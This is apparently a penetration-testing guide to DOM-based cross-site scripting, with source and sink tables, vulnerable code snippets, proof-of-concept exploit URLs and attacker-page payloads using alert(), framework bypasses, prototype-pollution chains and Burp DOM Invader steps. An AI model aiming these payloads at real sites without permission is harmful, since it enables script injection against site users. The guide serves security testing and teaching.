# DOM-Based Cross-Site Scripting (XSS)

> **OWASP Mapping:** WSTG-CLNT-01 — Testing for DOM-Based Cross-Site Scripting
> **OWASP Top 10:** A03:2021 — Injection
> **CWE:** CWE-79
> **Detection Risk:** Low
> **Impact Risk:** Medium

---

## Strategic Overview

DOM-based XSS occurs entirely within the client-side JavaScript execution environment. The vulnerability arises when JavaScript reads data from an attacker-controllable source and passes it to a dangerous sink that allows code execution or HTML injection. Unlike reflected or stored XSS, the malicious payload never reaches the server in the HTTP request/response — it is processed exclusively by the browser's JavaScript engine.

This makes DOM XSS particularly difficult to detect through server-side security controls, WAFs, and traditional log analysis. The payload may exist only in the URL fragment (`#`), which browsers do not send to the server at all. Modern single-page applications (SPAs) built with frameworks like React, Angular, and Vue are especially susceptible because they perform extensive client-side DOM manipulation.

## Technical Deep-Dive

### Sources and Sinks Model

DOM XSS follows a data flow from a **source** (where attacker-controlled data enters JavaScript) to a **sink** (where that data is used in a dangerous way).

#### Common Sources

| Source | Example | Notes |
|---|---|---|
| `location.hash` | `#payload` | Not sent to server |
| `location.search` | `?q=payload` | Sent to server but may not be validated |
| `location.href` | Full URL | Contains all URL components |
| `location.pathname` | `/path/payload` | Routing-based injection |
| `document.referrer` | Referrer URL | Attacker controls via linking page |
| `document.URL` | Full document URL | Similar to location.href |
| `window.name` | Cross-origin writable | Persists across navigations |
| `postMessage` data | Cross-origin messages | No built-in origin check |
| `document.cookie` | Cookie values | If attacker can set cookies |
| `Web Storage` | localStorage/sessionStorage | If attacker can write to storage |
| `URL parameters` via frameworks | Router params | Framework-specific parsing |

#### Common Sinks

**JavaScript execution sinks:**

```javascript
eval(userInput)
setTimeout(userInput, 1000)
setInterval(userInput, 1000)
new Function(userInput)
window.execScript(userInput)    // IE
```

**HTML injection sinks:**

```javascript
element.innerHTML = userInput
element.outerHTML = userInput
document.write(userInput)
document.writeln(userInput)
```

**DOM manipulation sinks:**

```javascript
element.insertAdjacentHTML('beforeend', userInput)
element.srcdoc = userInput      // iframe
DOMParser.parseFromString(userInput, 'text/html')
Range.createContextualFragment(userInput)
```

**URL/navigation sinks:**

```javascript
location.href = userInput
location.assign(userInput)
location.replace(userInput)
window.open(userInput)
element.src = userInput         // script, iframe, img
element.href = userInput        // a, link
```

**jQuery-specific sinks:**

```javascript
$(userInput)                    // jQuery selector injection
$element.html(userInput)
$element.append(userInput)
$element.prepend(userInput)
$element.after(userInput)
$element.before(userInput)
$.globalEval(userInput)
```

### Testing Methodology

#### Manual Source-Sink Tracing

1. **Identify sources in JavaScript**: Search the application's JavaScript for references to `location`, `document.URL`, `document.referrer`, `window.name`, and `postMessage` event listeners
2. **Trace data flow**: Follow the source data through variable assignments, function calls, and transformations to see if it reaches a sink
3. **Identify sanitization**: Check if any encoding, validation, or sanitization is applied between source and sink
4. **Craft payload**: Build a payload that survives any transformations and triggers execution at the sink

#### Practical Example

Vulnerable code:

```javascript
// Source: location.hash
var lang = location.hash.substring(1);
// Sink: innerHTML
document.getElementById('greeting').innerHTML = 'Language: ' + lang;
```

Exploitation:

```
https://target.com/page#<img src=x onerror=alert(document.domain)>
```

Another common pattern:

```javascript
// jQuery-based DOM XSS
var search = new URLSearchParams(location.search).get('q');
$('#results').html('Results for: ' + search);
```

Exploitation:

```
https://target.com/search?q=<img src=x onerror=alert(1)>
```

#### URL Fragment-Based DOM XSS

Since fragments are not sent to the server:

```javascript
// Vulnerable code
var page = location.hash.slice(1);
document.write('<script src="' + page + '"></script>');
```

```
https://target.com/#" onload="alert(1)
https://target.com/#javascript:alert(1)
```

#### document.referrer-Based DOM XSS

```javascript
// Vulnerable code
document.getElementById('back').innerHTML =
  '<a href="' + document.referrer + '">Go back</a>';
```

Attacker creates a page at `https://attacker.com/" onclick="alert(1)` and links to the target. When the user arrives, `document.referrer` contains the malicious value.

#### window.name-Based DOM XSS

`window.name` persists across navigations and is writable cross-origin:

```javascript
// Vulnerable code on target.com
eval(window.name);
// or
document.getElementById('content').innerHTML = window.name;
```

Attacker page:

```html
<script>
window.name = '<img src=x onerror=alert(document.domain)>';
location.href = 'https://target.com/vulnerable-page';
</script>
```

### Framework-Specific DOM XSS

#### React

React escapes values by default, but `dangerouslySetInnerHTML` bypasses this:

```jsx
// Vulnerable
function UserBio({bio}) {
  return <div dangerouslySetInnerHTML={{__html: bio}} />;
}

// Also vulnerable — href with user input
function Link({url}) {
  return <a href={url}>Click</a>;  // javascript: URLs work
}
```

Testing: search source for `dangerouslySetInnerHTML` and `href={` with user-controlled values.

#### Angular

Angular sanitizes by default but provides bypass functions:

```typescript
// Vulnerable — bypassing Angular sanitizer
this.sanitizer.bypassSecurityTrustHtml(userInput)
this.sanitizer.bypassSecurityTrustScript(userInput)
this.sanitizer.bypassSecurityTrustUrl(userInput)
this.sanitizer.bypassSecurityTrustResourceUrl(userInput)

// Also vulnerable — template injection (if user controls template)
// Angular compiles templates, so injecting Angular expressions can lead to XSS
```

Search for `bypassSecurityTrust` in Angular applications.

#### Vue.js

```html
<!-- Vulnerable — v-html renders raw HTML -->
<div v-html="userInput"></div>

<!-- Safe — v-text escapes content -->
<div v-text="userInput"></div>
```

Search for `v-html` directives with user-controlled data.

### Prototype Pollution to DOM XSS

Prototype pollution can introduce attacker-controlled values into the DOM XSS source-sink chain:

```javascript
// If prototype pollution exists:
Object.prototype.innerHTML = '<img src=x onerror=alert(1)>';

// Gadget code that reads from object properties:
var config = {};
// config.innerHTML is now polluted
element.innerHTML = config.innerHTML || 'default';
```

Common gadget libraries:

- **jQuery**: `$.extend(true, {}, userObject)` — deep merge can pollute prototype
- **Lodash**: `_.merge({}, userObject)` — prior to patched versions
- **Object.assign**: Not directly vulnerable (shallow copy) but can propagate pollution

Testing chain:

1. Find a prototype pollution vector (see separate guide)
2. Identify gadgets — properties read from objects that reach sinks
3. Pollute the prototype with a payload matching the gadget property

### DOM Invader (Burp Suite)

DOM Invader is Burp's built-in browser extension for finding DOM XSS.

#### Setup

1. Open Burp's embedded browser (or configure DOM Invader in Chrome)
2. Click the DOM Invader icon in the browser toolbar
3. Enable DOM Invader and configure canaries

#### Usage Workflow

1. **Enable canary injection**: DOM Invader automatically injects canaries into sources
2. **Browse the application**: Navigate through all functionality
3. **Check the DOM tab**: DOM Invader highlights when canaries reach sinks
4. **Analyze the flow**: Click on findings to see the source-to-sink data flow
5. **Test exploitation**: Use the "Exploit" button to generate a working payload

#### postMessage Testing with DOM Invader

1. Enable "postMessage interception" in DOM Invader settings
2. Browse pages that use postMessage
3. DOM Invader logs all messages and identifies handlers with weak origin checks
4. Use the "Resend" feature to modify and replay messages

#### Practical DOM Invader Walkthrough

```
1. Navigate to target application
2. Open DevTools > DOM Invader tab
3. Set canary string (e.g., "dominvader")
4. Enable "Inject canary into sources"
5. Browse application features
6. Check "Sinks" panel for canary appearances
7. For each hit: examine the stack trace to understand the data flow
8. Click "Exploit" for automated payload generation
9. Verify the exploit fires in a clean browser
```

### Manual Browser DevTools Approach

When DOM Invader is not available:

1. **Sources panel**: Set breakpoints on DOM manipulation APIs
2. **Console**: Monitor `document.write`, `innerHTML` assignments:
   ```javascript
   // Override innerHTML setter to detect writes
   var origSet = Object.getOwnPropertyDescriptor(Element.prototype, 'innerHTML').set;
   Object.defineProperty(Element.prototype, 'innerHTML', {
     set: function(val) {
       if (val.includes('CANARY')) {
         console.trace('innerHTML sink reached with canary');
         debugger;
       }
       return origSet.call(this, val);
     }
   });
   ```
3. **Network panel**: Confirm that payloads in `#fragment` are not sent to the server
4. **Event Listeners panel**: Review `message` event listeners for postMessage handlers

## Detection & Mitigation Awareness

DOM XSS mitigations that testers encounter:

- **Trusted Types API**: Enforces that only typed objects (not raw strings) can be assigned to dangerous sinks. When enabled, direct `innerHTML = string` throws an error.
- **CSP**: `script-src` restrictions limit what scripts can execute, but DOM XSS via `innerHTML` can still inject event handlers unless `unsafe-inline` is blocked.
- **Framework auto-escaping**: React, Angular, and Vue escape by default — look for explicit bypass functions.
- **DOMPurify**: Client-side sanitization library. Check version for known bypasses.

Why DOM XSS detection risk is low:

- Payload may never reach the server (fragment-based)
- No server-side log entries
- WAFs cannot inspect client-side execution
- CSP violation reports may be the only server-side indicator

## Cross-References

- [Reflected XSS](xss-reflected.md) — Server-side reflection variant
- [postMessage Abuse](postmessage-abuse.md) — postMessage as a DOM XSS source
- [DOM Clobbering](dom-clobbering.md) — Injecting named elements to control DOM properties
- [CSP Bypass](csp-bypass.md) — Bypassing CSP in DOM XSS scenarios

## References

- OWASP Testing Guide: Testing for DOM-Based XSS (WSTG-CLNT-01)
- PortSwigger Web Security Academy: DOM-Based XSS
- PortSwigger DOM Invader documentation
- CWE-79: Improper Neutralization of Input During Web Page Generation
- Trusted Types API specification (W3C)
- "DOM XSS Wiki" — Google research on DOM XSS sources and sinks
